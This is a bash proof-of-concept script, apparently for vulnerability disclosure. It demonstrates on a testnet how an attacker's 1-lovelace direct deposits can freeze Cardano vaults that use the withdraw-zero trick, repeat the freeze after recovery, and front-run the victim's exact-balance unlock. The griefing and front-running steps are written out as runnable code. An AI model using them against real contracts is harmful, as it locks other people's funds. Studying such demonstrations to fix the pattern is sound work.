#!/usr/bin/env bash
# Scenario 3 — recovery is possible but the grief is cheap, repeatable, and
# front-runnable.
#
#  (a) The victim CAN unlock by withdrawing the EXACT current balance instead
#      of 0 (the spend validator only requires the withdrawal to be present;
#      the withdraw validator still enforces the real owner-signature policy).
#  (b) But the attacker can re-deposit at any time for ~1 lovelace, re-bricking
#      the vault.
#  (c) Worse: because the required amount is "whatever the balance is at
#      validation time", an attacker who deposits again between the victim's
#      build and submit invalidates the victim's transaction (a front-run).
source "$(dirname "$0")/lib.sh"

VAULT_ADDR="$(cat "$VAULT_ADDR_FILE")"
VAULT_STAKE="$(cat "$VAULT_STAKE_FILE")"

# Make sure we are in the bricked state from scenario 2 (balance > 0, vault full)
if [ "$(utxo_json "$VAULT_ADDR" | jq 'length')" = "0" ]; then lock_vault 4; fi
if [ "$(vault_reward_balance)" = "0" ]; then attacker_direct_deposit 1; \
  for _ in $(seq 1 40); do [ "$(vault_reward_balance)" != "0" ] && break; sleep 1; done; fi

hr "(a) Recovery: unlock by withdrawing the EXACT balance ($(vault_reward_balance) lovelace)"
BAL="$(vault_reward_balance)"
if try_withdraw_spend "$BAL" >/dev/null 2>&1; then
  CLI transaction sign --tx-file "$WORK/spend.tx.raw" --signing-key-file "$USER_SKEY" \
    --testnet-magic "$MAGIC" --out-file "$WORK/spend.tx.signed"
  submit "$WORK/spend.tx.signed" >/dev/null && echo "submitted exact-drain unlock (amount=$BAL)"
  for _ in $(seq 1 60); do [ "$(utxo_json "$VAULT_ADDR" | jq 'length')" = "0" ] && break; sleep 1; done
fi
echo "vault UTxOs remaining: $(utxo_json "$VAULT_ADDR" | jq 'length')   reward balance: $(vault_reward_balance)"
[ "$(utxo_json "$VAULT_ADDR" | jq 'length')" = "0" ] && echo "RECOVERED: exact-amount withdrawal unlocks the batch."

hr "(b) Re-grief: attacker re-bricks the (re-locked) vault for 1 lovelace"
lock_vault 4 >/dev/null
echo "re-locked 4 UTxOs; reward balance: $(vault_reward_balance)"
attacker_direct_deposit 1
for _ in $(seq 1 40); do [ "$(vault_reward_balance)" != "0" ] && break; sleep 1; done
echo "attacker deposited; reward balance: $(vault_reward_balance)  -> withdraw-0 bricked again"

hr "(c) Front-run: victim builds an exact-amount unlock, attacker deposits again before submit"
BAL="$(vault_reward_balance)"
echo "victim builds unlock for the observed balance = $BAL lovelace"
try_withdraw_spend "$BAL" >/dev/null 2>&1
CLI transaction sign --tx-file "$WORK/spend.tx.raw" --signing-key-file "$USER_SKEY" \
  --testnet-magic "$MAGIC" --out-file "$WORK/spend.tx.signed"
echo "attacker front-runs with another 1-lovelace deposit..."
attacker_direct_deposit 1
for _ in $(seq 1 40); do [ "$(vault_reward_balance)" != "$BAL" ] && break; sleep 1; done
echo "new balance = $(vault_reward_balance) lovelace; victim's pre-built tx is now stale"
out="$(submit "$WORK/spend.tx.signed" 2>&1 || true)"
echo "$out" | grep -oE 'WithdrawalAmountsInexactInLegacyMode' | sed 's/^/  ledger failure: /' | head -1
if echo "$out" | grep -qiE 'Inexact'; then
  echo "FRONT-RUN CONFIRMED: the victim must know the balance at validation time,"
  echo "which the attacker controls -> the unlock can be perpetually denied."
else
  echo "(submit output): $out"
fi

hr "Takeaways"
cat <<'EOF'
  * The withdraw-0 trick on Plutus <= V3 is in Dijkstra "legacy mode": the
    top-level reward withdrawal must EXACTLY drain the reward account.
  * Dijkstra --direct-deposit lets anyone fund any registered reward account
    with no consent, so an attacker can make the balance != 0 at will.
  * Amount-0 then becomes invalid, freezing every UTxO guarded by the trick.
  * Recovery requires withdrawing the exact live balance, which the attacker
    can change for ~1 lovelace per block -> cheap, repeatable, front-runnable.
EOF
